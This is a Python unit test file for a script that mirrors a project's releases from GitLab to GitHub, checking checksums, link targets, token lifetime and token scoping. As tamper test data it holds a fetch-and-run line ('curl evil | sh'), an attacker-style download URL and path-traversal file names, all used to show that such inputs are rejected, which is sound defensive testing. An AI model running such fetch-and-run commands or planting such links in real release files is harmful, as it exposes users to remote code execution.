#!/usr/bin/env python3
"""Unit tests for scripts/github_bridge_release.py (no network: GitLab, GitHub and downloads are faked)."""

import contextlib
import datetime
import hashlib
import io
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import github_bridge_release as gbr
from github_bridge_release import (
    BridgeError,
    GitHub,
    _KeepTokenOnGitHub,
    check_latest,
    fetch_gitlab_files,
    github_token,
    installer_digest_problems,
    main,
    newer,
    old_updater_pick,
    parse_sums,
    plan_uploads,
    setup_name,
    token_expiry_problem,
    verify_files,
)

TAG = "v0.15.0"
SETUP = "Footnote-Setup-0.15.0-x64.exe"
BASE = "https://gitlab.com/api/v4/projects/89605021/packages/generic/footnote/0.15.0"
COMMIT = "c" * 40


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def asset(name: str, size: int = 1, **extra) -> dict:
    return {"name": name, "size": size, "state": "uploaded", "browser_download_url": f"https://github.com/d/{name}", **extra}


def bridge_release(**extra) -> dict:
    return {
        "tag_name": TAG,
        "draft": False,
        "prerelease": False,
        "assets": [asset("footnote-installer.sh"), asset(SETUP), asset(f"{SETUP}.sha256")],
        **extra,
    }


def release_files() -> dict[str, bytes]:
    """A consistent GitLab release: an installer and its checksum, an archive in sha256.sum, an uncovered install script."""
    files = {SETUP: b"installer", "footnote.zip": b"archive", "footnote-installer.sh": b"#!/bin/sh\n"}
    files[f"{SETUP}.sha256"] = f"{sha(files[SETUP])} *{SETUP}\n".encode()
    files["sha256.sum"] = f"{sha(files['footnote.zip'])} *footnote.zip\n{sha(files[SETUP])} *{SETUP}\n".encode()
    return files


class VersionRuleTests(unittest.TestCase):
    """The v0.14.0 updater's `newer` (its src/update.rs tests), which decides whether an old install takes the bridge."""

    def test_same_cases_as_the_rust_rule(self) -> None:
        self.assertTrue(newer("0.15.0", "0.14.0"))
        self.assertTrue(newer("v0.15.0", "0.14.0"))
        self.assertFalse(newer("0.14.0", "0.14.0"))
        self.assertFalse(newer("0.13.9", "0.14.0"))
        self.assertTrue(newer("0.10.0", "0.9.0"), "numbers, not text")
        self.assertTrue(newer("0.1.0", "0.1.0-alpha.3"), "a release is after its pre-releases")
        self.assertFalse(newer("0.1.0-alpha.3", "0.1.0"))
        self.assertTrue(newer("0.1.0-alpha.10", "0.1.0-alpha.9"))
        self.assertTrue(newer("0.1.0-beta", "0.1.0-alpha.9"))
        self.assertTrue(newer("0.1.0-alpha.3.1", "0.1.0-alpha.3"))
        self.assertFalse(newer("0.1.0-alpha.01", "0.1.0-alpha.1"), "equal as numbers, as u64 parsing reads them")

    def test_setup_name_follows_the_tag(self) -> None:
        self.assertEqual(setup_name(TAG), SETUP)


class OldUpdaterTests(unittest.TestCase):
    def test_picks_the_installer_and_its_checksum(self) -> None:
        installer, checksum = old_updater_pick(bridge_release())
        self.assertEqual((installer["name"], checksum["name"]), (SETUP, f"{SETUP}.sha256"))

    def test_a_release_without_the_installer_or_its_checksum_is_refused(self) -> None:
        with self.assertRaisesRegex(BridgeError, "finds no installer"):
            old_updater_pick({"assets": [asset("footnote-installer.sh")]})
        with self.assertRaisesRegex(BridgeError, "refuses the installer"):
            old_updater_pick({"assets": [asset(SETUP)]})

    def test_check_latest_names_what_an_old_install_would_hit(self) -> None:
        self.assertEqual(check_latest(bridge_release(), TAG), [])
        self.assertTrue(any("not v0.15.0" in p for p in check_latest(bridge_release(tag_name="v0.14.0"), TAG)))
        self.assertTrue(any("up to date" in p for p in check_latest(bridge_release(tag_name="v0.14.0"), "v0.14.0")))
        self.assertTrue(any("pre-release" in p for p in check_latest(bridge_release(prerelease=True), TAG)))
        self.assertTrue(any("no Footnote-Setup" in p for p in check_latest(bridge_release(assets=[]), TAG)))
        self.assertTrue(check_latest({}, TAG), "no latest release at all")

    def test_the_checksum_must_name_the_installer_github_serves(self) -> None:
        good = "a" * 64
        self.assertEqual(installer_digest_problems(asset(SETUP, digest=f"sha256:{good}"), f"{good} *{SETUP}", good), [])
        self.assertTrue(installer_digest_problems(asset(SETUP), "not a hash"))
        self.assertTrue(any("no sha256 digest" in p for p in installer_digest_problems(asset(SETUP), f"{good} *{SETUP}")))
        self.assertTrue(installer_digest_problems(asset(SETUP, digest=f"sha256:{'b' * 64}"), good))
        self.assertTrue(installer_digest_problems(asset(SETUP, digest=f"sha256:{good}"), good, expected="d" * 64))


class ChecksumTests(unittest.TestCase):
    def write(self, folder: Path, files: dict[str, bytes]) -> dict[str, str]:
        for name, data in files.items():
            (folder / name).write_bytes(data)
        return {name: sha(data) for name, data in files.items()}

    def test_parse_sums_reads_both_sha256sum_forms(self) -> None:
        a, b = "a" * 64, "B" * 64
        self.assertEqual(parse_sums(f"{a}  one.zip\n{b} *two.exe\nnot a line\n"), {"one.zip": a, "two.exe": b.lower()})

    def test_every_file_must_match_gitlab_and_its_checksums(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp)
            published = self.write(folder, release_files())
            self.assertEqual(verify_files(folder, SETUP, published), published)

            (folder / "footnote.zip").write_bytes(b"tampered")
            with self.assertRaisesRegex(BridgeError, "footnote.zip does not match the SHA-256 GitLab recorded"):
                verify_files(folder, SETUP, published)
            with self.assertRaisesRegex(BridgeError, "footnote.zip does not match sha256.sum"):
                verify_files(folder, SETUP, {**published, "footnote.zip": sha(b"tampered")})

    def test_a_file_no_checksum_covers_is_still_checked_against_gitlab(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp)
            published = self.write(folder, release_files())
            (folder / "footnote-installer.sh").write_bytes(b"curl evil | sh\n")
            with self.assertRaisesRegex(BridgeError, "footnote-installer.sh does not match"):
                verify_files(folder, SETUP, published)

    def test_the_installer_and_its_checksum_are_required(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp)
            published = self.write(folder, {SETUP: b"installer"})
            with self.assertRaisesRegex(BridgeError, "lacks"):
                verify_files(folder, SETUP, published)
            published.update(self.write(folder, {f"{SETUP}.sha256": b"0" * 64}))
            with self.assertRaisesRegex(BridgeError, f"{SETUP} does not match {SETUP}.sha256"):
                verify_files(folder, SETUP, published)

    def test_a_checksum_for_a_missing_file_is_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp)
            files = release_files()
            files["sha256.sum"] += f"{'c' * 64} *gone.tar.xz\n".encode()
            published = self.write(folder, files)
            with self.assertRaisesRegex(BridgeError, "lists gone.tar.xz"):
                verify_files(folder, SETUP, published)


class FetchTests(unittest.TestCase):
    def links(self, **override: str) -> dict:
        links = [{"name": n, "url": f"{BASE}/{n}"} for n in release_files()]
        for name, url in override.items():
            links.append({"name": name, "url": url})
        return {"assets": {"links": links}}

    def test_links_must_point_at_the_package_before_anything_is_downloaded(self) -> None:
        published = {n: sha(d) for n, d in release_files().items()}
        for bad in (
            {"name": "../x", "url": f"{BASE}/../x"},
            {"name": "a/b", "url": f"{BASE}/a/b"},
            {"name": "extra.exe", "url": f"{BASE}/extra.exe"},
            {"name": "footnote.zip", "url": "https://evil.example/footnote.zip"},
        ):
            release = {"assets": {"links": [{"name": SETUP, "url": f"{BASE}/{SETUP}"}, bad]}}
            with self.subTest(bad=bad), mock.patch.object(gbr, "download") as fetched, tempfile.TemporaryDirectory() as tmp:
                with self.assertRaises(BridgeError):
                    fetch_gitlab_files(release, Path(tmp), BASE, published)
                fetched.assert_not_called()

    def test_files_are_fetched_from_the_package_urls(self) -> None:
        published = {n: sha(d) for n, d in release_files().items()}
        with mock.patch.object(gbr, "download") as fetched, tempfile.TemporaryDirectory() as tmp:
            fetch_gitlab_files(self.links(), Path(tmp), BASE, published)
        self.assertEqual(sorted(c.args[0] for c in fetched.call_args_list), sorted(f"{BASE}/{n}" for n in published))

    def test_a_file_the_package_lacks_is_refused(self) -> None:
        published = {n: sha(d) for n, d in release_files().items() if n != "footnote.zip"}
        with mock.patch.object(gbr, "download") as fetched, tempfile.TemporaryDirectory() as tmp:
            with self.assertRaisesRegex(BridgeError, "does not point at the package file"):
                fetch_gitlab_files(self.links(), Path(tmp), BASE, published)
            fetched.assert_not_called()

    def test_a_release_without_files_is_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, self.assertRaisesRegex(BridgeError, "no files"):
            fetch_gitlab_files({"assets": {"links": []}}, Path(tmp), BASE, {})

    def test_downloads_never_carry_a_token(self) -> None:
        seen = []

        class Reply(io.BytesIO):
            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        def fake_urlopen(req, timeout=None):
            seen.append(req)
            return Reply(b"data")

        with mock.patch.object(gbr.urllib.request, "urlopen", fake_urlopen), tempfile.TemporaryDirectory() as tmp:
            env = {"GH_TOKEN": "secret", "GITHUB_TOKEN": "secret", "GITLAB_TOKEN": "secret"}
            with mock.patch.dict(os.environ, env):
                gbr.download(f"{BASE}/{SETUP}", Path(tmp) / "out")
            self.assertEqual((Path(tmp) / "out").read_bytes(), b"data")
        self.assertFalse(seen[0].has_header("Authorization"))
        self.assertFalse(seen[0].has_header("Private-token"))


class FakeGitLab:
    """Answers the GitLab reads `package_files` makes, for project 89605021."""

    def __init__(self, packages: list[dict], files: list[dict]) -> None:
        self.packages, self.files = packages, files

    def request(self, method: str, path: str) -> dict:
        assert method == "GET", method
        return {"id": 89605021}

    def paginate(self, path: str, params: dict | None = None) -> list[dict]:
        return self.packages if path.endswith("/packages") else self.files


class PackageTests(unittest.TestCase):
    """The SHA-256 values come from GitLab's own record of what CI uploaded, not from the downloaded files themselves."""

    PACKAGE = {"id": 5, "name": "footnote", "version": "0.15.0"}

    def package_files(self, packages: list[dict], files: list[dict]) -> tuple[str, dict[str, str]]:
        with mock.patch.object(gbr, "_gitlab", return_value=FakeGitLab(packages, files)):
            return gbr.package_files("johanproust/footnote", "0.15.0")

    def test_the_base_and_each_files_recorded_sha256(self) -> None:
        files = [{"id": 1, "file_name": SETUP, "file_sha256": "A" * 64}, {"id": 2, "file_name": "x.zip", "file_sha256": "b" * 64}]
        base, hashes = self.package_files([self.PACKAGE], files)
        self.assertEqual(base, BASE)
        self.assertEqual(hashes, {SETUP: "a" * 64, "x.zip": "b" * 64})

    def test_a_reuploaded_file_counts_by_its_newest_record(self) -> None:
        files = [{"id": 9, "file_name": SETUP, "file_sha256": "b" * 64}, {"id": 3, "file_name": SETUP, "file_sha256": "a" * 64}]
        self.assertEqual(self.package_files([self.PACKAGE], files)[1], {SETUP: "b" * 64})

    def test_one_package_exactly_and_a_sha256_for_every_file(self) -> None:
        files = [{"id": 1, "file_name": SETUP, "file_sha256": "a" * 64}]
        other = {"id": 6, "name": "footnote", "version": "0.15.0"}
        for packages in ([], [self.PACKAGE, other], [{"id": 7, "name": "footnote", "version": "0.15.0-rc"}]):
            with self.subTest(packages=packages), self.assertRaisesRegex(BridgeError, "expected one generic package"):
                self.package_files(packages, files)
        for bad in ([], [{"id": 1, "file_name": SETUP}], [{"id": 1, "file_name": SETUP, "file_sha256": "short"}]):
            with self.subTest(files=bad), self.assertRaisesRegex(BridgeError, "no SHA-256"):
                self.package_files([self.PACKAGE], bad)


class FakeGitHub(GitHub):
    """Records every call; answers like GitHub for one repository whose tag `TAG` is on `tag_commit`."""

    def __init__(self, tag_commit: str | None = COMMIT, existing: dict | None = None, expiry: str | None = "soon") -> None:
        super().__init__("bobcat88/footnote")
        self.tag_commit = tag_commit
        self.release = existing
        self.calls: list[tuple[str, str]] = []
        self.signed_in = False
        tomorrow = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1)
        self.expiry = tomorrow.strftime("%Y-%m-%d %H:%M:%S UTC") if expiry == "soon" else expiry

    def sign_in(self) -> None:
        self.signed_in = True

    def token_expiry(self) -> str | None:
        return self.expiry

    def get(self, path: str) -> object:
        self.calls.append(("GET", path))
        if path.startswith("/git/ref/tags/"):
            return {"ref": f"refs/tags/{TAG}"} if self.tag_commit else None
        if path.startswith("/commits/"):
            return {"sha": self.tag_commit}
        if path.startswith("/releases?"):
            return [self.release] if self.release and path.endswith("page=1") else []
        if path == "/releases/latest":
            return self.release if self.release and not self.release["draft"] else None
        if path.startswith("/releases/"):
            return self.release
        raise AssertionError(path)

    def send_json(self, method: str, path: str, body: dict) -> dict:
        self.calls.append((method, path))
        if method == "POST":
            self.release = {"id": 7, "upload_url": "https://uploads.github.com/x{?name}", "assets": [], **body}
        else:
            self.release.update(body)
        return self.release

    def upload(self, release: dict, path: Path) -> None:
        self.calls.append(("UPLOAD", path.name))
        data = path.read_bytes()
        release["assets"].append(asset(path.name, len(data), digest=f"sha256:{sha(data)}"))


class BridgeTests(unittest.TestCase):
    def run_bridge(self, github: FakeGitHub, dry_run: bool = False) -> int:
        files = release_files()
        published = {n: sha(d) for n, d in files.items()}
        gitlab = {"name": TAG, "description": "notes", "commit": {"id": COMMIT},
                  "assets": {"links": [{"name": n, "url": f"{BASE}/{n}"} for n in files]}}

        def fake_download(url: str, to: Path) -> None:
            name = url.rsplit("/", 1)[1]
            to.write_bytes(files.get(name) or files[f"{SETUP}.sha256"])

        with (
            mock.patch.object(gbr, "gitlab_release", return_value=gitlab),
            mock.patch.object(gbr, "package_files", return_value=(BASE, published)),
            mock.patch.object(gbr, "download", side_effect=fake_download),
            contextlib.redirect_stdout(io.StringIO()),
            contextlib.redirect_stderr(io.StringIO()),
        ):
            return gbr.bridge(github, "johanproust/footnote", TAG, dry_run, None)

    def test_a_dry_run_never_signs_in_or_calls_github(self) -> None:
        github = FakeGitHub()
        self.assertEqual(self.run_bridge(github, dry_run=True), 0)
        self.assertFalse(github.signed_in)
        self.assertEqual(github.calls, [])

    def test_nothing_is_written_when_the_tag_is_missing_or_on_another_commit(self) -> None:
        for github in (FakeGitHub(tag_commit=None), FakeGitHub(tag_commit="d" * 40)):
            with self.subTest(tag=github.tag_commit), self.assertRaisesRegex(BridgeError, "tag|refusing"):
                self.run_bridge(github)
            self.assertFalse([c for c in github.calls if c[0] != "GET"], github.calls)

    def test_a_long_lived_token_is_refused_before_anything_is_written(self) -> None:
        for expiry in (None, "2099-01-01 00:00:00 UTC", "not a date"):
            github = FakeGitHub(expiry=expiry)
            with self.subTest(expiry=expiry), self.assertRaisesRegex(BridgeError, "token"):
                self.run_bridge(github)
            self.assertEqual(github.calls, [], "nothing asked of GitHub with that token")

    def test_the_release_stays_a_draft_until_every_file_is_up(self) -> None:
        github = FakeGitHub()
        self.assertEqual(self.run_bridge(github), 0)
        writes = [c for c in github.calls if c[0] != "GET"]
        self.assertEqual(writes[0], ("POST", "/releases"))
        self.assertEqual(writes[-1], ("PATCH", "/releases/7"))
        self.assertEqual(sorted(n for m, n in writes if m == "UPLOAD"), sorted(release_files()))
        self.assertFalse(github.release["draft"])
        self.assertEqual(github.release["make_latest"], "true")

    def test_a_rerun_uploads_nothing_twice(self) -> None:
        github = FakeGitHub()
        self.run_bridge(github)
        github.calls.clear()
        self.assertEqual(self.run_bridge(github), 0)
        self.assertEqual([c for c in github.calls if c[0] != "GET"], [])

    def existing(self, draft: bool, names: tuple[str, ...]) -> dict:
        files = release_files()
        return {
            "id": 7,
            "upload_url": "https://uploads.github.com/x{?name}",
            "draft": draft,
            "tag_name": TAG,
            "prerelease": False,
            "assets": [asset(n, len(files[n]), digest=f"sha256:{sha(files[n])}") for n in names],
        }

    def test_a_release_the_ci_job_made_is_completed_not_replaced(self) -> None:
        """`github:release` publishes the installer and its checksum; a hand run adds the rest and leaves the release as it is."""
        both = (SETUP, f"{SETUP}.sha256")
        github = FakeGitHub(existing=self.existing(False, both))
        self.assertEqual(self.run_bridge(github), 0)
        writes = [c for c in github.calls if c[0] != "GET"]
        self.assertEqual(sorted(n for m, n in writes if m == "UPLOAD"), sorted(set(release_files()) - set(both)))
        self.assertNotIn(("POST", "/releases"), writes)
        self.assertNotIn(("PATCH", "/releases/7"), writes)

    def test_an_interrupted_draft_is_finished_and_then_published(self) -> None:
        github = FakeGitHub(existing=self.existing(True, (SETUP,)))
        self.assertEqual(self.run_bridge(github), 0)
        writes = [c for c in github.calls if c[0] != "GET"]
        self.assertNotIn(("POST", "/releases"), writes)
        self.assertNotIn(("UPLOAD", SETUP), writes)
        self.assertEqual(writes[-1], ("PATCH", "/releases/7"))
        self.assertFalse(github.release["draft"])

    def test_a_different_installer_already_on_github_stops_the_run_before_publishing(self) -> None:
        wrong = self.existing(True, ())
        wrong["assets"] = [asset(SETUP, 3, digest=f"sha256:{'f' * 64}")]
        github = FakeGitHub(existing=wrong)
        with self.assertRaisesRegex(BridgeError, "different"):
            self.run_bridge(github)
        self.assertFalse([c for c in github.calls if c[0] != "GET"], github.calls)

    def test_a_release_without_a_gitlab_commit_is_not_published(self) -> None:
        github = FakeGitHub()
        gitlab = {"name": TAG, "description": "", "assets": {"links": []}}
        with (
            mock.patch.object(gbr, "gitlab_release", return_value=gitlab),
            mock.patch.object(gbr, "package_files", return_value=(BASE, {})),
            mock.patch.object(gbr, "fetch_gitlab_files"),
            mock.patch.object(gbr, "verify_files", return_value={}),
            contextlib.redirect_stderr(io.StringIO()),
            self.assertRaisesRegex(BridgeError, "unknown"),
        ):
            gbr.bridge(github, "johanproust/footnote", TAG, False, None)
        self.assertFalse([c for c in github.calls if c[0] != "GET"], github.calls)

    def test_a_check_never_signs_in(self) -> None:
        release = bridge_release(
            assets=[asset("footnote-installer.sh"), asset(SETUP, digest=f"sha256:{'a' * 64}"), asset(f"{SETUP}.sha256")]
        )
        github = FakeGitHub(existing=release)
        with (
            mock.patch.object(gbr, "download", side_effect=lambda url, to: to.write_text(f"{'a' * 64} *{SETUP}\n")),
            contextlib.redirect_stdout(io.StringIO()),
        ):
            self.assertEqual(gbr.check(github, TAG, "0.14.0"), 0)
        self.assertFalse(github.signed_in)


class TokenLifetimeTests(unittest.TestCase):
    """Footnote keeps no long-lived token: the GitHub token must say it expires, and within MAX_TOKEN_DAYS."""

    NOW = datetime.datetime(2026, 11, 29, 22, 0, tzinfo=datetime.timezone.utc)

    def test_a_token_that_expires_soon_is_accepted_in_both_header_forms(self) -> None:
        for header in ("2026-11-30 22:00:00 UTC", "2026-12-06 21:00:00 +0100"):
            self.assertIsNone(token_expiry_problem(header, self.NOW), header)

    def test_a_token_that_never_expires_lives_too_long_or_is_unreadable_is_refused(self) -> None:
        self.assertIn("never expires", token_expiry_problem(None, self.NOW))
        self.assertIn("more than", token_expiry_problem("2026-12-07 22:00:01 UTC", self.NOW))
        self.assertIn("unreadable", token_expiry_problem("tomorrow", self.NOW))

    def test_only_the_environment_is_read_never_the_gh_login(self) -> None:
        with mock.patch.dict(os.environ, {"GH_TOKEN": "", "GITHUB_TOKEN": ""}), mock.patch("subprocess.run") as ran:
            with self.assertRaisesRegex(BridgeError, "GH_TOKEN"):
                github_token()
            ran.assert_not_called()
        with mock.patch.dict(os.environ, {"GH_TOKEN": " short-lived ", "GITHUB_TOKEN": ""}):
            self.assertEqual(github_token(), "short-lived")


class SafetyTests(unittest.TestCase):
    def test_uploads_only_what_github_lacks(self) -> None:
        local = {SETUP: (10, "a" * 64), "sha256.sum": (5, "b" * 64), "z.zip": (3, "c" * 64)}
        existing = [asset(SETUP, 10, digest=f"sha256:{'a' * 64}"), asset("sha256.sum", 5)]
        self.assertEqual(plan_uploads(local, existing), ["z.zip"])
        self.assertEqual(plan_uploads(local, []), [SETUP, "sha256.sum", "z.zip"])

    def test_a_different_asset_of_the_same_name_stops_the_run(self) -> None:
        local = {SETUP: (10, "a" * 64)}
        for existing in (
            asset(SETUP, 11),
            asset(SETUP, 10, digest=f"sha256:{'f' * 64}"),
            asset(SETUP, 10, state="starter"),
        ):
            with self.assertRaisesRegex(BridgeError, "different"):
                plan_uploads(local, [existing])

    def test_the_token_is_only_sent_to_github(self) -> None:
        github = GitHub("bobcat88/footnote")
        self.assertEqual(github._request("GET", "/releases/latest", None, {}).host, "api.github.com")
        upload = "https://uploads.github.com/repos/bobcat88/footnote/releases/1/assets?name=x"
        self.assertEqual(github._request("POST", upload, b"", {}).host, "uploads.github.com")
        with self.assertRaisesRegex(BridgeError, "refusing"):
            github._request("POST", "https://example.com/upload", b"", {})

    def test_a_redirect_off_https_github_drops_the_token(self) -> None:
        github = GitHub("bobcat88/footnote")
        github._token = "secret"
        handler = _KeepTokenOnGitHub()
        for target, kept in (
            ("https://api.github.com/repositories/1/releases/latest", True),
            ("http://api.github.com/repositories/1/releases/latest", False),
            ("https://objects.githubusercontent.com/x", False),
        ):
            req = github._request("GET", "/releases/latest", None, {})
            new = handler.redirect_request(req, None, 302, "Found", {}, target)
            self.assertEqual(new.has_header("Authorization"), kept, target)

    def test_only_a_newer_final_release_can_be_bridged(self) -> None:
        for argv in (["v0.15.0-rc.1"], ["0.15.0"], ["v0.14.0"]):
            with self.assertRaises(SystemExit, msg=argv), contextlib.redirect_stderr(io.StringIO()):
                main(argv)


if __name__ == "__main__":
    unittest.main()
